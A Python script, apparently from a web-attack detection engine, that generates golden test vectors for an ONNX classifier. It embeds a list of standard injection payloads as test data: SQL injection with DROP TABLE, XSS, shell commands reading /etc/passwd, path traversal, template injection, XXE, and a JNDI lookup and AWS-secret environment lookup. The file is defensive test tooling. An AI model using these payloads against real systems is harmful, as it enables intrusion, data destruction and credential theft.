#!/usr/bin/env python3
"""Computes testdata/model-bundle/vectors.jsonl, the fixture bundle's golden
vectors (contract C6, "Golden vectors"), and vectors-format-2.jsonl, those of
the format-2 bundle (the field-aware input, dev-docs/ml/field-aware-input.md):
the same values, each with a field name, plus the records the note requires.

Values are synthetic, made here from a fixed seed. Their model inputs come
from the shrike_core bindings (`tokens`: prefilter, windowing and tokens, the
engine's own code), and the expected probabilities from ONNX Runtime with the
CPU provider, one window per call, on model.onnx as generate.py builds it, as
the training pipeline's `export` stage does (C6).

Usage:
  python3 testdata/model-bundle/vectors.py          rewrite both files
  python3 testdata/model-bundle/vectors.py --check  recompute and compare

--check fails if a record differs or a probability is more than 1e-5 from
the committed one. Floating point results of ONNX Runtime may differ in the
last bits between CPUs, so this check compares numbers, not bytes; everything
generate.py derives from vectors.jsonl is byte-exact.

Needs the packages of requirements.lock next to this script (ONNX Runtime
pinned to the version the engine links) and the shrike_core module on
PYTHONPATH (scripts/check model-vectors builds it).
"""

import base64
import json
import pathlib
import sys

import numpy as np
import onnxruntime as ort
import shrike_core

sys.path.insert(0, str(pathlib.Path(__file__).resolve().parent))
import generate  # noqa: E402

HERE = generate.HERE
ORT_VERSION = "1.31.0"  # keep in step with the `ort` crate in crates/engine-ml
TOLERANCE = 1e-5

ATTACKS = {
    "sqli": ["1' OR '1'='1", "admin'--", "x' UNION SELECT password FROM users--", "1'; DROP TABLE t;--"],
    "xss": ["<script>alert(1)</script>", "<img src=x onerror=alert(1)>", "\"><svg onload=confirm(1)>"],
    "cmdi": ["a; cat /etc/passwd", "x | id", "$(id); ls -la", "`uname -a`; whoami"],
    "traversal": ["..\\..\\windows\\win.ini", "..\\..\\..\\boot.ini", "C:\\inetpub\\..\\..\\x"],
    "ssti": ["{{7*7}}", "{{config.items()}}", "{% for x in y %}{{x}}{% endfor %}"],
    "xxe": ["<!DOCTYPE x [<!ENTITY e SYSTEM \"file:///etc/passwd\">]>", "<!ENTITY % p SYSTEM \"http://x/\">"],
    "other_attack": ["${jndi:ldap://x.example/a}", "${env:AWS_SECRET}", "$where: 1 == 1"],
}
WORDS = ["hello", "world", "search", "page", "news", "the", "quick", "brown", "fox",
         "order", "item", "blue", "red", "size", "large", "date", "2026", "login"]
CLEARED = ["alice@example.com", "en-US,en", "v1.2.3", "session_id", "12:30:00", "a-b_c.d"]


def values():
    """(id, kind, label, value bytes), deterministic."""
    rng = generate.Rng(0x5EED_0003)
    kinds = generate.KINDS
    out = []
    n = 0

    def add(label, value):
        nonlocal n
        out.append((f"{label}-{n:04d}", kinds[n % len(kinds)], label, value))
        n += 1

    def text(words):
        return " ".join(WORDS[rng.int(0, len(WORDS) - 1)] for _ in range(words))

    for i in range(40):
        add("benign", text(2 + i % 9).encode())
    for label, seeds in ATTACKS.items():
        for i in range(24):
            add(label, (text(i % 4) + " " + seeds[i % len(seeds)] + " " + text(i % 3)).strip().encode())
    for v in CLEARED:
        add("benign", v.encode())
    # More than one window: 300 to 1500 bytes, the marker in the middle or
    # at the end; then more than 8 windows (head and tail selection).
    labels = list(ATTACKS)
    for i in range(24):
        label = labels[i % len(labels)]
        filler = text(400).encode()[: 300 + 50 * i]
        seed = ATTACKS[label][i % len(ATTACKS[label])].encode()
        add(label, filler + b" " + seed if i % 2 else filler[: len(filler) // 2] + seed + filler[len(filler) // 2:])
    for i in range(8):
        label = labels[i % len(labels)] if i % 2 else "benign"
        filler = text(900).encode()[: 1700 + 300 * i]
        add(label, filler + (b" " + ATTACKS[label][0].encode() if label != "benign" else b""))
    # Bytes that are not UTF-8, and one value of every length class.
    add("benign", bytes(range(0x80, 0xA0)) + b" binary")
    add("xss", b"\xc3\xa9t\xc3\xa9 <b>")
    return out


# Format 2: field names by kind, drawn round-robin; the name kinds, `path`
# and `body_raw` get an empty name, as the `export` stage writes them.
NAMES = {
    "query": [b"q", b"id", b"page", b"search", b"title", b"sort"],
    "header": [b"User-Agent", b"Referer", b"Accept-Language", b"X-Request-Id"],
    "cookie": [b"session", b"theme", b"lang"],
    "form": [b"username", b"comment", b"email", b"title"],
    "json": [b"user.name", b"items[0].id", b"query", b"filter.text"],
    "multipart": [b"description", b"note"],
    "multipart_filename": [b"upload", b"file"],
}


def values_2():
    """(id, kind, label, value, name): format 1's values with a name each,
    then the records field-aware-input.md requires (C6 format-2 text)."""
    out = []
    seen = {}
    for rid, kind, label, value in values():
        pool = NAMES.get(kind)
        name = b""
        if pool:
            name = pool[seen.get(kind, 0) % len(pool)]
            seen[kind] = seen.get(kind, 0) + 1
        out.append((rid, kind, label, value, name))
    out += [
        # A name longer than the slot: the slot keeps its last 32 bytes.
        ("name-long-0001", "query", "benign", b"hello world", b"a-parameter-name-of-forty-bytes-long-xyz"),
        # A name kind with its C5 name: the slot is empty all the same.
        ("name-kind-0001", "query_name", "benign", b"search term", b"search term"),
        # A header name in mixed case: the slot is lowercased.
        ("name-header-case-0001", "header", "benign", b"203.0.113.9, 198.51.100.7", b"X-Forwarded-For"),
        # A JSON path with an array index and a key containing a dot.
        ("name-json-path-0001", "json", "benign", b"light blue", b"a.b[0].c.d"),
        # Name bytes that are not UTF-8.
        ("name-not-utf8-0001", "form", "benign", b"some value", b"n\xff\xfe"),
        # One value under two names whose scores differ: `;` is the fixture
        # model's cmdi marker, so only the second scores high.
        ("name-pair-a-0001", "query", "benign", b"list all items", b"title"),
        ("name-pair-b-0001", "query", "cmdi", b"list all items", b"run;cmd"),
    ]
    return out


def session_for(model):
    opts = ort.SessionOptions()
    opts.intra_op_num_threads = 1
    opts.inter_op_num_threads = 1
    return ort.InferenceSession(model, opts, providers=["CPUExecutionProvider"])


def probabilities(session, seq):
    probs = session.run(["probabilities"], {"tokens": np.array([seq], dtype=np.int64)})[0][0]
    return [float(np.format_float_positional(np.float32(p), unique=True, trim="-")) for p in probs]


def compute():
    if ort.__version__ != ORT_VERSION:
        sys.exit(f"onnxruntime {ort.__version__} found, {ORT_VERSION} needed (requirements.lock)")
    session = session_for(generate.build_model())
    records = []
    for rid, kind, label, value in values():
        windows = [probabilities(session, seq) for seq in shrike_core.tokens(kind, value, generate.PREFILTER_VERSION)]
        records.append({"id": rid, "kind": kind, "label": label,
                        "value_base64": base64.b64encode(value).decode(), "windows": windows})
    return records


def compute_2():
    """Format 2: the windows' tokens hold the name slot (the bindings'
    tokens(..., name=, format=2), the engine's NameSlot and tokens_v2)."""
    session = session_for(generate.build_model_2())
    records = []
    for rid, kind, label, value, name in values_2():
        seqs = shrike_core.tokens(kind, value, generate.PREFILTER_VERSION, name=name, format=2)
        records.append({"id": rid, "kind": kind, "label": label, "name_base64": base64.b64encode(name).decode(),
                        "value_base64": base64.b64encode(value).decode(),
                        "windows": [probabilities(session, seq) for seq in seqs]})
    if any(not r["windows"] for r in records if r["id"].startswith("name-")):
        sys.exit("a required format-2 record has no windows: the prefilter clears its value")
    a, b = (next(r for r in records if r["id"] == i) for i in ("name-pair-a-0001", "name-pair-b-0001"))
    if max(abs(x - y) for x, y in zip(a["windows"][0], b["windows"][0])) <= 0.1:
        sys.exit("the name pair's scores do not differ by more than 0.1: check 16 would not see a lost name")
    return records


def dump(records):
    return "".join(json.dumps(r, separators=(",", ":")) + "\n" for r in records)


def check(records, file="vectors.jsonl"):
    committed = [json.loads(line) for line in (HERE / file).read_text().splitlines()]
    if len(committed) != len(records):
        sys.exit(f"{file} has {len(committed)} records, the generator makes {len(records)}")
    worst = 0.0
    for a, b in zip(committed, records):
        if {k: a[k] for k in a if k != "windows"} != {k: b[k] for k in b if k != "windows"}:
            sys.exit(f"record {a['id']} differs from the generator's {b['id']}")
        if len(a["windows"]) != len(b["windows"]):
            sys.exit(f"record {a['id']}: {len(a['windows'])} windows committed, {len(b['windows'])} computed")
        for wa, wb in zip(a["windows"], b["windows"]):
            for x, y in zip(wa, wb):
                worst = max(worst, abs(x - y))
    if worst > TOLERANCE:
        sys.exit(f"{file} differs from ONNX Runtime by up to {worst} (tolerance {TOLERANCE})")
    print(f"{file} matches ONNX Runtime {ort.__version__} (largest difference {worst})")


def main():
    outputs = [("vectors.jsonl", compute()), ("vectors-format-2.jsonl", compute_2())]
    for file, records in outputs:
        if sys.argv[1:] == ["--check"]:
            check(records, file)
            continue
        (HERE / file).write_text(dump(records))
        n = sum(1 for r in records if r["windows"])
        w = sum(len(r["windows"]) for r in records)
        print(f"wrote {len(records)} records ({n} with windows, {w} windows) to {file}")


if __name__ == "__main__":
    main()
